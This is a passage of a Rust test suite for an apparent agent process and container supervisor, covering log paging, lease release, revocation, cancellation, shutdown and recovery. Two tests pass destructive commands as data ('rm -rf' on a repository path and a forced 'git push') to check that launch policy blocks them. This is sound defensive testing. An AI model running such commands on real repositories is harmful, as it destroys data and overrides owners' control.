            json!({"containerId":row.id.as_str(),"afterBytes":"1048576","maxBytes":1024}),
            Some(1),
        ));
        let OperationResult::ContainersLogs { value } = later_logs else {
            panic!("wrong later logs result")
        };
        let (later, _) = artifacts
            .read_exact(&*fx.store, &context, &value, 1_048_576)
            .unwrap();
        if later.len() == 1024 {
            break;
        }
        if std::time::Instant::now() >= logs_deadline {
            let first = result(fx.query_at(
                &context,
                "containers.logs",
                json!({"containerId":row.id.as_str(),"afterBytes":"0","maxBytes":1048576}),
                Some(1),
            ));
            let OperationResult::ContainersLogs { value } = first else {
                panic!("wrong diagnostic logs result")
            };
            let (first, _) = artifacts
                .read_exact(&*fx.store, &context, &value, 1_048_576)
                .unwrap();
            panic!(
                "late log page stayed at {} bytes; first page has {} bytes",
                later.len(),
                first.len()
            );
        }
        std::thread::sleep(Duration::from_millis(100));
    }
    let stderr_deadline = std::time::Instant::now() + Duration::from_secs(10);
    loop {
        // The selected CLI may order its two native log streams differently. Locate the
        // marker in that backend's merged stream before testing a deep page around it.
        let mut spec =
            ProcessSpec::new(&[executable.clone(), "logs".into(), row.id.as_str().into()]).unwrap();
        spec.capture_output = true;
        spec.merge_output = true;
        let mut tree = NativeProcessHost.spawn(&spec).unwrap();
        let (mut merged, _) = tree.take_output().unwrap();
        let mut full_logs = Vec::new();
        std::io::Read::read_to_end(&mut merged, &mut full_logs).unwrap();
        assert_eq!(
            until_empty(&mut *tree, Duration::from_secs(10))
                .expect("logs process finished")
                .exit_code,
            Some(0)
        );
        let Some(marker_at) = full_logs
            .windows(b"stderr-marker".len())
            .position(|window| window == b"stderr-marker")
        else {
            assert!(
                std::time::Instant::now() < stderr_deadline,
                "stderr log marker never arrived"
            );
            std::thread::sleep(Duration::from_millis(100));
            continue;
        };
        let stderr_logs = result(fx.query_at(
            &context,
            "containers.logs",
            json!({"containerId":row.id.as_str(),"afterBytes":marker_at.saturating_sub(32).to_string(),"maxBytes":1024}),
            Some(1),
        ));
        let OperationResult::ContainersLogs { value } = stderr_logs else {
            panic!("wrong stderr logs result")
        };
        let (stderr_page, _) = artifacts
            .read_exact(&*fx.store, &context, &value, 1_048_576)
            .unwrap();
        if String::from_utf8_lossy(&stderr_page).contains("stderr-marker") {
            break;
        }
        assert!(
            std::time::Instant::now() < stderr_deadline,
            "stderr log page never arrived"
        );
        std::thread::sleep(Duration::from_millis(100));
    }
    let stop = fx.command_keyed(
        &context,
        "containers.stop",
        "native-effect-stop",
        json!({"containerId":row.id.as_str(),"expectedRevision":running.revision.to_string()}),
        Some(1),
    );
    let stop_id = match recorded(stop).0 {
        DomainDecision::Accepted { operation_id } => operation_id,
        other => panic!("expected accepted stop: {other:?}"),
    };
    let op = fx
        .read(|snapshot| snapshot.operations().operation(&stop_id))
        .unwrap();
    assert!(matches!(
        service.execute_effect(&op, &fx.authority()),
        ContainerEffectOutcome::Completed(_)
    ));
    assert!(matches!(
        service.observe_effect(&op, &fx.authority()),
        ContainerEffectOutcome::Completed(_)
    ));
    let stopped = fx
        .read(|snapshot| snapshot.resources().container(&row.id))
        .unwrap();
    assert_eq!(stopped.phase, ContainerPhase::Stopped);
    for lease in &stopped.resource_lease_ids {
        assert_eq!(
            fx.read(|snapshot| snapshot.resources().lease(lease))
                .unwrap()
                .phase,
            LeasePhase::Released
        );
    }
    let human = fx.ctx("user-a", PrincipalKind::Human, Some("project-a"));
    let restart = fx.command_keyed(
        &human,
        "containers.start",
        "native-effect-restart",
        json!({"containerId":row.id.as_str(),"expectedRevision":stopped.revision.to_string()}),
        Some(1),
    );
    let restart_id = match recorded(restart).0 {
        DomainDecision::Accepted { operation_id } => operation_id,
        other => panic!("expected accepted restart: {other:?}"),
    };
    let restarting = fx
        .read(|snapshot| snapshot.resources().container(&row.id))
        .unwrap();
    assert_eq!(restarting.resource_lease_ids.len(), 2);
    for lease in &restarting.resource_lease_ids {
        assert_eq!(
            fx.read(|snapshot| snapshot.resources().lease(lease))
                .unwrap()
                .phase,
            LeasePhase::Held
        );
    }
    let op = fx
        .read(|snapshot| snapshot.operations().operation(&restart_id))
        .unwrap();
    assert!(matches!(
        service.execute_effect(&op, &fx.authority()),
        ContainerEffectOutcome::Completed(_)
    ));
    fx.h.set_now(T0 + 86_400_001);
    fx.reconcile(ReconcileCause::Sweep);
    for lease in &restarting.resource_lease_ids {
        assert_eq!(
            fx.read(|snapshot| snapshot.resources().lease(lease))
                .unwrap()
                .phase,
            LeasePhase::Held
        );
    }
    let report = service.stop_agent_work_for_root(&root("root-a"), Duration::from_secs(20));
    assert_eq!(report.verified_stopped, vec![row.id.clone()]);
    assert!(report.uncertain.is_empty());
    let closed = fx
        .read(|snapshot| snapshot.resources().container(&row.id))
        .unwrap();
    assert_eq!(closed.phase, ContainerPhase::Stopped);
    for lease in &closed.resource_lease_ids {
        assert_eq!(
            fx.read(|snapshot| snapshot.resources().lease(lease))
                .unwrap()
                .phase,
            LeasePhase::Released
        );
    }
    let untouched = std::process::Command::new(&executable)
        .args(["inspect", "--format", "{{.State.Running}}", &external])
        .output()
        .unwrap();
    assert!(untouched.status.success());
    assert_eq!(String::from_utf8_lossy(&untouched.stdout).trim(), "true");
    let refused = fx.command_keyed(
        &context,
        "containers.create",
        "native-effect-refused-create",
        json!({"spec":{"engineId":engine,"projectId":"project-a","image":QUALIFIED_IMAGE,
            "command":[],"mounts":[],"ports":[],
            "environment":[{"name":"TOKEN","credentialRef":"missing"}],
            "resourceIds":["refused-slot"]}}),
        Some(1),
    );
    let refused_id = match recorded(refused).0 {
        DomainDecision::Accepted { operation_id } => operation_id,
        other => panic!("expected accepted create: {other:?}"),
    };
    let refused_row = fx
        .read(|snapshot| {
            snapshot.resources().containers(
                &ContainerFilter::Project(project("project-a")),
                None,
                10,
            )
        })
        .into_iter()
        .find(|candidate| candidate.create_operation_id == refused_id)
        .unwrap();
    let refused_op = fx
        .read(|snapshot| snapshot.operations().operation(&refused_id))
        .unwrap();
    assert!(matches!(
        service.execute_effect(&refused_op, &fx.authority()),
        ContainerEffectOutcome::Failed(_)
    ));
    let failed = fx
        .read(|snapshot| snapshot.resources().container(&refused_row.id))
        .unwrap();
    assert_eq!(failed.phase, ContainerPhase::Failed);
    for lease in &failed.resource_lease_ids {
        assert_eq!(
            fx.read(|snapshot| snapshot.resources().lease(lease))
                .unwrap()
                .phase,
            LeasePhase::Released
        );
    }
    let archive_restart = fx.command_keyed(
        &context,
        "containers.start",
        "native-effect-archive-restart",
        json!({"containerId":row.id.as_str(),"expectedRevision":closed.revision.to_string()}),
        Some(1),
    );
    let archive_restart_id = match recorded(archive_restart).0 {
        DomainDecision::Accepted { operation_id } => operation_id,
        other => panic!("expected accepted archive test restart: {other:?}"),
    };
    let archive_op = fx
        .read(|snapshot| snapshot.operations().operation(&archive_restart_id))
        .unwrap();
    assert!(matches!(
        service.execute_effect(&archive_op, &fx.authority()),
        ContainerEffectOutcome::Completed(_)
    ));
    fx.h.sql("UPDATE projects SET lifecycle='Archived', revision=revision+1 WHERE id='project-a'");
    let archived_report = service.shutdown_agent_work(Duration::from_secs(20));
    assert_eq!(archived_report.verified_stopped, vec![row.id.clone()]);
    assert!(archived_report.uncertain.is_empty());
    fx.h.sql("UPDATE projects SET lifecycle='Active', revision=revision+1 WHERE id='project-a'");
    let archived_stopped = fx
        .read(|snapshot| snapshot.resources().container(&row.id))
        .unwrap();
    let restart = fx.command_keyed(
        &human,
        "containers.start",
        "native-effect-revocation-restart",
        json!({"containerId":row.id.as_str(),"expectedRevision":archived_stopped.revision.to_string()}),
        Some(1),
    );
    let restart_id = match recorded(restart).0 {
        DomainDecision::Accepted { operation_id } => operation_id,
        other => panic!("expected accepted revocation restart: {other:?}"),
    };
    let restart_op = fx
        .read(|snapshot| snapshot.operations().operation(&restart_id))
        .unwrap();
    assert!(matches!(
        service.execute_effect(&restart_op, &fx.authority()),
        ContainerEffectOutcome::Completed(_)
    ));
    let user = fx.ctx("user-a", PrincipalKind::Human, None);
    fx.write(move |tx| {
        let revision = tx
            .authority()
            .principal(&actor("agent-a"))?
            .unwrap()
            .revision;
        devworks_core::authority::service::revoke_principal(tx, &user, &actor("agent-a"), revision)
            .map_err(|_| StorageError::ScopeDenied)
    });
    let revoked_report = service.reconcile_revoked_agent_work(Duration::from_secs(20));
    assert_eq!(revoked_report.verified_stopped, vec![row.id.clone()]);
    assert!(revoked_report.uncertain.is_empty());
    assert_eq!(
        fx.read(|snapshot| snapshot.resources().container(&row.id))
            .unwrap()
            .phase,
        ContainerPhase::Stopped
    );
    let user = fx.ctx("user-a", PrincipalKind::Human, None);
    fx.write(move |tx| {
        let revision = tx
            .authority()
            .principal(&actor("agent-a"))?
            .unwrap()
            .revision;
        auth::bind_principal(
            tx,
            &user,
            NewPrincipalBinding {
                actor: actor("agent-a"),
                kind: PrincipalKind::Agent,
                role: Some(AgentRole::Worker),
                project_id: Some(project("project-a")),
                tool_families: None,
                bound_by: actor("user-a"),
            },
            Some(revision),
        )
        .map_err(|_| StorageError::ScopeDenied)
    });
    let stopped = fx
        .read(|snapshot| snapshot.resources().container(&row.id))
        .unwrap();
    let restart = fx.command_keyed(
        &human,
        "containers.start",
        "native-effect-policy-restart",
        json!({"containerId":row.id.as_str(),"expectedRevision":stopped.revision.to_string()}),
        Some(1),
    );
    let restart_id = match recorded(restart).0 {
        DomainDecision::Accepted { operation_id } => operation_id,
        other => panic!("expected accepted policy restart: {other:?}"),
    };
    let restart_op = fx
        .read(|snapshot| snapshot.operations().operation(&restart_id))
        .unwrap();
    assert!(matches!(
        service.execute_effect(&restart_op, &fx.authority()),
        ContainerEffectOutcome::Completed(_)
    ));
    fx.write(move |tx| {
        let scope = ConfigScope::Workspace;
        let current = model::current_layer(tx.configuration(), &scope)?;
        let key = devworks_core::authority::policy::ACCESS_PROFILE_KEY;
        let schema = serde_json::to_value(descriptor(key).unwrap().schema_ref()).unwrap();
        let assignment: SettingAssignment = serde_json::from_value(
            json!({"key":key,"value":{"schema":schema,"value":"projectScope"}}),
        )
        .unwrap();
        let plan = model::plan(&current, &[assignment]);
        assert!(plan.is_valid());
        let body = model::body(&plan, &actor("user-a"), tx.now_ms(), json!({"kind":"test"}));
        tx.configuration().append_revision(
            &scope,
            model::NAMESPACE,
            current.revision,
            model::BODY_SCHEMA_VERSION,
            body,
        )?;
        Ok(())
    });
    let narrowed = service.reconcile_revoked_agent_work(Duration::from_secs(20));
    assert_eq!(narrowed.verified_stopped, vec![row.id.clone()]);
    assert!(narrowed.uncertain.is_empty());
}

#[test]
fn cancellation_during_native_launch_stops_the_registered_tree() {
    let _serial = serial();
    let fx = Fx::new();
    let (spawned_tx, spawned_rx) = std::sync::mpsc::channel();
    let (resume_tx, resume_rx) = std::sync::mpsc::channel();
    let supervisor = ProcessSupervisor::new(
        fx.store.clone(),
        Arc::new(DelayedRegistrationHost {
            spawned: spawned_tx,
            resume: Mutex::new(resume_rx),
        }),
        fx.svc.clone(),
    );
    let (fs, roots) = policy_parts();
    let policy = LaunchPolicy {
        fs: &fs,
        roots: &roots,
        protected_branches: &[],
    };
    let actor = fx.agent("agent-a", "project-a", "s-a");
    std::thread::scope(|scope| {
        let launch = scope.spawn(|| {
            supervisor
                .launch(
                    &actor,
                    LaunchRequest {
                        spec: sleeping_tree(30),
                        operation_id: None,
                        lease: None,
                        approved_hold: false,
                    },
                    &policy,
                )
                .unwrap()
        });
        spawned_rx
            .recv_timeout(Duration::from_secs(10))
            .expect("native child spawned");
        let records = fx.read(|r| r.resources().processes(&ProcessFilter::Unsettled, None, 10));
        assert_eq!(records.len(), 1);
        assert_eq!(records[0].phase, ProcessPhase::Launching);
        let target = OwnedProcess {
            id: records[0].id.clone(),
            identity: devworks_core::ports::process::NativeIdentity {
                pid: 0,
                birth: String::new(),
                group: None,
            },
            lease: None,
        };
        assert!(matches!(
            supervisor.cancel(&target, Duration::from_millis(100), Duration::from_secs(5)),
            Ok(StopOutcome::Uncertain(_))
        ));
        resume_tx.send(()).unwrap();
        let owned = launch.join().unwrap();
        let result = supervisor.poll(&owned).unwrap();
        assert!(matches!(result, Some(StopOutcome::Reaped { .. })));
        let id = owned.id.clone();
        assert_eq!(
            fx.read(move |r| r.resources().process(&id)).unwrap().phase,
            ProcessPhase::Reaped
        );
    });
}

#[test]
fn scoped_process_registered_after_project_archival_retains_its_cleanup_hold() {
    let _serial = serial();
    let fx = Fx::new();
    let (spawned, child) = std::sync::mpsc::channel();
    let (resume, registration) = std::sync::mpsc::channel();
    let supervisor = ProcessSupervisor::new(
        fx.store.clone(),
        Arc::new(DelayedRegistrationHost {
            spawned,
            resume: Mutex::new(registration),
        }),
        fx.svc.clone(),
    );
    let (fs, roots) = policy_parts();
    let actor = fx.agent("agent-a", "project-a", "s-a");
    std::thread::scope(|scope| {
        let launch = scope.spawn(|| {
            supervisor.launch_scoped(
                &actor,
                LaunchRequest {
                    spec: sleeping_tree(30),
                    operation_id: None,
                    lease: None,
                    approved_hold: false,
                },
                &LaunchPolicy {
                    fs: &fs,
                    roots: &roots,
                    protected_branches: &[],
                },
                ProcessScope {
                    checkout: None,
                    verify_empty: Arc::new(|_| false),
                },
            )
        });
        child.recv_timeout(Duration::from_secs(5)).unwrap();
        let records = fx.read(|read| {
            read.resources()
                .processes(&ProcessFilter::UnsettledRoot(root("root-a")), None, 10)
        });
        let [intent] = records.as_slice() else {
            panic!("expected one scoped launch intent, got {records:?}");
        };
        assert!(intent.scope_verification_required);
        assert_eq!(intent.phase, ProcessPhase::Launching);
        assert_eq!(intent.pid, None);
        fx.h.sql(
            "UPDATE projects SET lifecycle='Archived', revision=revision+1 WHERE id='project-a'",
        );
        resume.send(()).unwrap();
        assert!(matches!(launch.join().unwrap(),
            Err(LaunchRefusal::LateStopUnverified(id)) if id == intent.id));
        let records = fx.read(|read| {
            read.resources()
                .processes(&ProcessFilter::UnsettledRoot(root("root-a")), None, 10)
        });
        assert!(matches!(records.as_slice(), [record]
            if record.id == intent.id && record.phase == ProcessPhase::Uncertain));
    });
}

#[test]
fn generic_process_approval_cannot_bypass_owned_git_push_resolution() {
    let _serial = serial();
    let fx = Fx::new();
    let supervisor = fx.supervisor();
    let (fs, roots) = policy_parts();
    let policy = LaunchPolicy {
        fs: &fs,
        roots: &roots,
        protected_branches: &[],
    };
    let actor = fx.agent("agent-a", "project-a", "s-a");
    for approved in [false, true] {
        let spec = ProcessSpec::new(&[
            "git".into(),
            "push".into(),
            "--force".into(),
            "origin".into(),
            "abc:refs/heads/task-alias".into(),
        ])
        .unwrap();
        assert!(matches!(
            supervisor.launch(
                &actor,
                LaunchRequest {
                    spec,
                    operation_id: None,
                    lease: None,
                    approved_hold: approved
                },
                &policy
            ),
            Err(LaunchRefusal::GitPushOwnerRequired)
        ));
    }
    assert!(supervisor.owned().is_empty());
}

#[test]
fn launch_preflight_blocks_destructive_commands_before_anything_runs() {
    let _serial = serial();
    let fx = Fx::new();
    let sup = fx.supervisor();
    // The target is a registered primary repository in a scratch directory: refused on every
    // platform, and harmless even if a regression let it run.
    let scratch = Scratch::new("launch");
    let repo = scratch.path("repo");
    std::fs::create_dir_all(format!("{repo}/.git")).unwrap();
    fx.h.sql_with(
        "INSERT INTO repositories(id,canonical_location,revision) VALUES('repo-a',?1,1)",
        &repo,
    );
    let fs = NativeFilesystem::default();
    let roots = ProtectedRoots::read(&*fx.store, Vec::new(), None).unwrap();
    let policy = LaunchPolicy {
        fs: &fs,
        roots: &roots,
        protected_branches: &[],
    };
    let a = fx.agent("agent-a", "project-a", "s-a");
    for approved in [false, true] {
        let spec = ProcessSpec::new(&["rm".into(), "-rf".into(), repo.clone()]).unwrap();
        let refusal = sup
            .launch(
                &a,
                LaunchRequest {
                    spec,
                    operation_id: None,
                    lease: None,
                    approved_hold: approved,
                },
                &policy,
            )
            .unwrap_err();
        assert!(
            matches!(refusal, LaunchRefusal::Blocked(_)),
            "approval never unlocks a refusal: {refusal:?}"
        );
    }
    assert_eq!(fx.events("DestructiveOperationBlocked").len(), 2);
    let none = fx.read(|r| r.resources().processes(&ProcessFilter::Unsettled, None, 10));
    assert!(none.is_empty(), "nothing was recorded or started");
    // A missing program is recorded Failed with its attribution.
    let spec = ProcessSpec::new(&["devworks-no-such-program-xyz".into()]).unwrap();
    assert!(matches!(
        sup.launch(
            &a,
            LaunchRequest {
                spec,
                operation_id: None,
                lease: None,
                approved_hold: false
            },
            &policy
        ),
        Err(LaunchRefusal::Spawn(_))
    ));
    let failed = fx.events("ProcessLaunchFailed");
    assert_eq!(failed.len(), 1);
    assert_eq!(failed[0].root_id, Some(root("root-a")));
}

/// A stop asked for before a launch recorded its tree is held, and the launch stops the tree as
/// soon as it registers.
#[cfg(unix)]
#[test]
fn a_stop_held_before_the_launch_records_its_tree_is_applied_at_launch() {
    let _serial = serial();
    let fx = Fx::new();
    let sup = fx.supervisor();
    let (fs, roots) = policy_parts();
    let policy = LaunchPolicy {
        fs: &fs,
        roots: &roots,
        protected_branches: &[],
    };
    let a = fx.agent("agent-a", "project-a", "s-a");
    let reserved = id("held-launch");
    sup.hold_cancel(&reserved);
    let p = sup
        .launch_reserved(
            &a,
            LaunchRequest {
                spec: sleeping_tree(30),
                operation_id: None,
                lease: None,
                approved_hold: false,
            },
            &policy,
            reserved.clone(),
        )
        .unwrap();
    let stored = fx.read(|r| r.resources().process(&p.id)).unwrap();
    assert_eq!(stored.phase, ProcessPhase::Reaped, "{stored:?}");
    assert_eq!(NativeProcessHost.probe(&p.identity), Probe::Gone);
}

/// The record says when a requested stop ended a running tree, whatever its exit code; a tree
/// that exited on its own before the stop keeps its own outcome.
#[cfg(unix)]
#[test]
fn a_frozen_clock_cannot_prevent_escalating_a_native_process_stop() {
    use devworks_core::ports::{ManualMonotonicClock, MonotonicClock};
    use std::io::{BufRead, BufReader};
    let _serial = serial();
    let fx = Fx::new();
    let clock = Arc::new(ManualMonotonicClock::default());
    let started = clock.monotonic_now();
    let sup = fx.supervisor().with_monotonic_clock(clock.clone());
    let (fs, roots) = policy_parts();
    let policy = LaunchPolicy {
        fs: &fs,
        roots: &roots,
        protected_branches: &[],
    };
    let mut spec = shell("trap '' TERM; printf 'ready\\n'; sleep 6");
    spec.capture_output = true;
    let process = sup
        .launch(
            &fx.agent("agent-a", "project-a", "s-a"),
            LaunchRequest {
                spec,
                operation_id: None,
                lease: None,
                approved_hold: false,
            },
            &policy,
        )
        .unwrap();
    let (out, _err) = sup.take_output(&process).unwrap();
    let (send, recv) = std::sync::mpsc::sync_channel(1);
    std::thread::spawn(move || {
        let mut line = String::new();
        BufReader::new(out).read_line(&mut line).unwrap();
        let _ = send.send(line);
    });
    assert_eq!(
        recv.recv_timeout(Duration::from_secs(5)).unwrap(),
        "ready\n"
    );
    let wall = Instant::now();
    let outcome = sup
        .cancel(&process, Duration::from_millis(25), Duration::from_secs(2))
        .unwrap();
    assert!(
        matches!(
            outcome,
            StopOutcome::Reaped {
                graceful: false,
                ..
            }
        ),
        "{outcome:?}"
    );
    assert!(wall.elapsed() < Duration::from_secs(5));
    assert_eq!(clock.monotonic_now(), started);
}

#[cfg(unix)]
#[test]
fn a_stop_that_ends_a_running_tree_is_recorded_on_the_process() {
    let _serial = serial();
    let fx = Fx::new();
    let sup = fx.supervisor();
    let (fs, roots) = policy_parts();
    let policy = LaunchPolicy {
        fs: &fs,
        roots: &roots,
        protected_branches: &[],
    };
    let a = fx.agent("agent-a", "project-a", "s-a");
    let launch = |script: &str| {
        sup.launch(
            &a,
            LaunchRequest {
                spec: shell(script),
                operation_id: None,
                lease: None,
                approved_hold: false,
            },
            &policy,
        )
        .unwrap()
    };
    // Traps the cooperative stop and exits 0: the stop still ended it.
    let trapping = launch("trap 'exit 0' TERM; while :; do sleep 0.05; done");
    std::thread::sleep(Duration::from_millis(300));
    let outcome = sup
        .cancel(&trapping, Duration::from_secs(2), Duration::from_secs(10))
        .unwrap();
    assert!(
        matches!(
            outcome,
            StopOutcome::Reaped {
                graceful: true,
                exit_code: Some(0),
                ..
            }
        ),
        "{outcome:?}"
    );
    let stored = fx.read(|r| r.resources().process(&trapping.id)).unwrap();
    assert_eq!(stored.detail.as_deref(), Some(STOPPED_ON_REQUEST));
    // Exits before the stop and is not polled first: the stop finds it already gone.
    let exited = launch("exit 3");
    std::thread::sleep(Duration::from_millis(300));
    let outcome = sup
        .cancel(&exited, Duration::from_secs(2), Duration::from_secs(10))
        .unwrap();
    assert!(
        matches!(
            outcome,
            StopOutcome::Reaped {
                exit_code: Some(3),
                ..
            }
        ),
        "{outcome:?}"
    );
    let stored = fx.read(|r| r.resources().process(&exited.id)).unwrap();
    assert_eq!((stored.exit_code, stored.detail), (Some(3), None));
    assert!(
        fx.events("ProcessStopRequested").len() == 1,
        "only the running tree was stopped"
    );
}

#[test]
fn bounded_cancellation_reaps_the_tree_and_transfers_its_physical_lease() {
    let _serial = serial();
    let fx = Fx::new();
    fx.register(MachineResource {
        name: "gpu".into(),
        capacity: 1,
        physical: true,
        labels: vec![],
    });
    let sup = fx.supervisor();
    let (fs, roots) = policy_parts();
    let policy = LaunchPolicy {
        fs: &fs,
        roots: &roots,
        protected_branches: &[],
    };
    let a = fx.agent("agent-a", "project-a", "s-a");
    let b = fx.agent("agent-b", "project-b", "s-b");
    let la = lease(fx.acquire(&a, "gpu", json!({"leaseMs": "1000"})));
    // A stale fence never starts a process.
    let stale = sup.launch(
        &a,
        LaunchRequest {
            spec: sleeping_tree(30),
            operation_id: None,
            lease: Some(LeaseClaim {
                resource: "gpu".into(),
                lease: la.id.clone(),
                fence: 9,
            }),
            approved_hold: false,
        },
        &policy,
    );
    assert!(matches!(
        stale,
        Err(LaunchRefusal::Resource(DispatchFailure::Refused(
            DispatchRefusal::LeaseLost
        )))
    ));
    let p = sup
        .launch(
            &a,
            LaunchRequest {
                spec: sleeping_tree(30),
                operation_id: None,
                lease: Some(LeaseClaim {
                    resource: "gpu".into(),
                    lease: la.id.clone(),
                    fence: 1,
                }),
                approved_hold: false,
            },
            &policy,
        )
        .expect("launched");
    let record = {
        let id = p.id.clone();
        fx.read(move |r| r.resources().process(&id)).unwrap()
    };
    assert_eq!(record.phase, ProcessPhase::Running);
    assert_eq!(record.pid, Some(i64::from(p.identity.pid)));
    assert_eq!(
        (
            record.actor.clone(),
            record.root_id.clone(),
            record.lease_id.clone()
        ),
        (actor("agent-a"), Some(root("root-a")), Some(la.id.clone()))
    );
    let lb = lease(fx.acquire(&b, "gpu", json!({})));
    // The lease expires while the tree runs: uncertain, the waiter is not granted.
    fx.h.set_now(T0 + 5_000);
    fx.reconcile(ReconcileCause::Sweep);
    assert_eq!(fx.stored(&la).phase, LeasePhase::Uncertain);
    assert_eq!(fx.stored(&lb).phase, LeasePhase::Waiting);
    assert!(sup.poll(&p).unwrap().is_none());
    // Bounded cancellation reaps the whole tree, then the lease transfers in the same unit.
    let started = std::time::Instant::now();
    let outcome = sup
        .cancel(&p, Duration::from_secs(2), Duration::from_secs(10))
        .unwrap();
    assert!(started.elapsed() < Duration::from_secs(10));
    assert!(matches!(outcome, StopOutcome::Reaped { .. }), "{outcome:?}");
    assert_eq!(NativeProcessHost.probe(&p.identity), Probe::Gone);
    assert_eq!(fx.stored(&la).end_reason, Some(LeaseEndReason::Reconciled));
    let granted = fx.stored(&lb);
    assert_eq!((granted.phase, granted.fence), (LeasePhase::Held, 2));
    assert!(sup.owned().is_empty());
    // A finished tree is reaped by polling.
    let quick = sup
        .launch(
            &b,
            LaunchRequest {
                spec: shell("exit 0"),
                operation_id: None,
                lease: None,
                approved_hold: false,
            },
            &policy,
        )
        .unwrap();
    assert!(matches!(
        sup.wait(&quick, Duration::from_secs(10)).unwrap(),
        Some(StopOutcome::Reaped {
            exit_code: Some(0),
            ..
        })
    ));
    for kind in ["ProcessStarted", "ProcessStopRequested", "ProcessReaped"] {
        assert!(!fx.events(kind).is_empty(), "{kind}");
    }
    // Shutdown with nothing owned only reconciles.
    assert!(
        sup.shutdown(Duration::from_millis(100), Duration::from_secs(1))
            .into_result()
            .unwrap()
            .is_empty()
    );
}

#[test]
fn shutdown_cancels_every_owned_tree_within_one_bound() {
    let _serial = serial();
    let fx = Fx::new();
    let sup = fx.supervisor();
    let (fs, roots) = policy_parts();
    let policy = LaunchPolicy {
        fs: &fs,
        roots: &roots,
        protected_branches: &[],
    };
    let a = fx.agent("agent-a", "project-a", "s-a");
    // A work root's writers are stopped alone (GIT-07 cleanup, archival), others keep running.
    let other = fx.agent("agent-b", "project-b", "s-b");
    let theirs = sup
        .launch(
            &other,
            LaunchRequest {
                spec: sleeping_tree(30),
                operation_id: None,
                lease: None,
                approved_hold: false,
            },
            &policy,
        )
        .unwrap();
    let mine = sup
        .launch(
            &a,
            LaunchRequest {
                spec: sleeping_tree(30),
                operation_id: None,
                lease: None,
                approved_hold: false,
            },
            &policy,
        )
        .unwrap();
    let stopped = all_recorded(sup.stop(
        &StopScope::Root(root("root-a")),
        Duration::from_millis(500),
        Duration::from_secs(10),
    ))
    .unwrap();
    assert_eq!(
        stopped.iter().map(|(i, _)| i.clone()).collect::<Vec<_>>(),
        vec![mine.id.clone()]
    );
    assert_eq!(NativeProcessHost.probe(&mine.identity), Probe::Gone);
    assert_eq!(NativeProcessHost.probe(&theirs.identity), Probe::Alive);
    let launched: Vec<_> = (0..2)
        .map(|_| {
            sup.launch(
                &a,
                LaunchRequest {
                    spec: sleeping_tree(30),
                    operation_id: None,
                    lease: None,
                    approved_hold: false,
                },
                &policy,
            )
            .unwrap()
        })
        .collect();
    let started = std::time::Instant::now();
    let out = sup
        .shutdown(Duration::from_millis(500), Duration::from_secs(10))
        .into_result()
        .unwrap();
    assert!(started.elapsed() < Duration::from_secs(10));
    assert_eq!(
        out.len(),
        3,
        "the other project's tree and the two new ones"
    );
    assert!(
        out.iter()
            .all(|(_, o)| matches!(o, StopOutcome::Reaped { .. })),
        "{out:?}"
    );
    assert_eq!(NativeProcessHost.probe(&theirs.identity), Probe::Gone);
    for p in &launched {
        assert_eq!(NativeProcessHost.probe(&p.identity), Probe::Gone);
    }
    assert_eq!(
        fx.events("ResourcesReconciled").last().unwrap().payload["cause"],
        "Shutdown"
    );
}

#[test]
fn scoped_process_keeps_cleanup_held_until_full_quiescence_or_human_confirmation() {
    let _serial = serial();
    let fx = Fx::new();
    let sup = fx.supervisor();
    let (fs, roots) = policy_parts();
    let policy = LaunchPolicy {
        fs: &fs,
        roots: &roots,
        protected_branches: &[],
    };
    let agent = fx.agent("agent-a", "project-a", "s-a");
    let user = fx.ctx("user-a", PrincipalKind::Human, None);
    let verified = Arc::new(std::sync::atomic::AtomicBool::new(false));
    let launch = |spec| {
        let verified = verified.clone();
        sup.launch_scoped(
            &agent,
            LaunchRequest {
                spec,
                operation_id: None,
                lease: None,
                approved_hold: false,
            },
            &policy,
            ProcessScope {
                checkout: None,
                verify_empty: Arc::new(move |process| {
                    assert_ne!(process.identity.pid, 0);
                    verified.load(Ordering::SeqCst)
                }),
            },
        )
        .unwrap()
    };
    let exited = launch(shell("exit 0"));
    assert!(matches!(
        sup.wait(&exited, Duration::from_secs(5)).unwrap(),
        Some(StopOutcome::Uncertain(_))
    ));
    let running = launch(sleeping_tree(30));
    let exited_id = exited.id.clone();
    let running_id = running.id.clone();
    let holds = |fx: &Fx| {
        fx.read(move |read| {
            read.resources()
                .processes(&ProcessFilter::UnsettledRoot(root("root-a")), None, 10)
        })
    };
    let stopped = all_recorded(sup.stop(
        &StopScope::Root(root("root-a")),
        Duration::from_millis(25),
        Duration::from_secs(5),
    ))
    .unwrap();
    assert_eq!(stopped.len(), 2);
    assert!(
        stopped
            .iter()
            .all(|(_, outcome)| matches!(outcome, StopOutcome::Uncertain(_)))
    );
    assert_eq!(holds(&fx).len(), 2);
    assert!(
        holds(&fx)
            .iter()
            .all(|p| { p.phase == ProcessPhase::Uncertain && p.scope_verification_required })
    );
    assert!(matches!(
        sup.confirm_stopped(&user, &exited_id),
        Err(ConfirmRefusal::StillOwned)
    ));
    verified.store(true, Ordering::SeqCst);
    assert!(matches!(
        sup.poll(&exited).unwrap(),
        Some(StopOutcome::Reaped { .. })
    ));
    verified.store(false, Ordering::SeqCst);
    let shutdown = sup
        .shutdown(Duration::ZERO, Duration::from_secs(5))
        .into_result()
        .unwrap();
    assert!(matches!(
        shutdown.as_slice(),
        [(_, StopOutcome::Uncertain(_))]
    ));
    assert_eq!(holds(&fx)[0].id, running_id);

    fx.write(|tx| {
        tx.resources().insert_process(NewProcess {
            id: id("scoped-before-identity"),
            platform: NativeProcessHost.platform().into(),
            scope_verification_required: true,
            scope_worktree_id: None,
            program: "sh".into(),
            argv_sha256: "a".repeat(64),
            operation_id: None,
            lease_id: None,
            actor: actor("agent-a"),
            session_id: None,
            project_id: Some(project("project-a")),
            root_id: Some(root("root-a")),
            assignment_id: None,
        })?;
        Ok(())
    });
    drop(sup);
    let fx = fx.restart();
    let sup = fx.supervisor();
    let report = sup.recover().unwrap();
    assert_eq!(
        (report.killed, report.lost, report.reaped, report.uncertain),
        (0, 1, 0, 1)
    );
    let held = holds(&fx);
    assert_eq!(held.len(), 2);
    assert!(
        held.iter()
            .any(|p| p.id == running_id && p.phase == ProcessPhase::Uncertain)
    );
    assert!(
        held.iter()
            .any(|p| p.id == id("scoped-before-identity") && p.phase == ProcessPhase::Lost)
    );
    let user = fx.ctx("user-a", PrincipalKind::Human, None);
    for held in held {
        let record = sup.confirm_stopped(&user, &held.id).unwrap();
        assert_eq!(record.phase, ProcessPhase::Reaped);
    }
    assert!(holds(&fx).is_empty());
}

#[test]
fn recovery_kills_trees_of_an_earlier_boot_and_holds_lost_launches_for_a_person() {
    let _serial = serial();
    let fx = Fx::new();
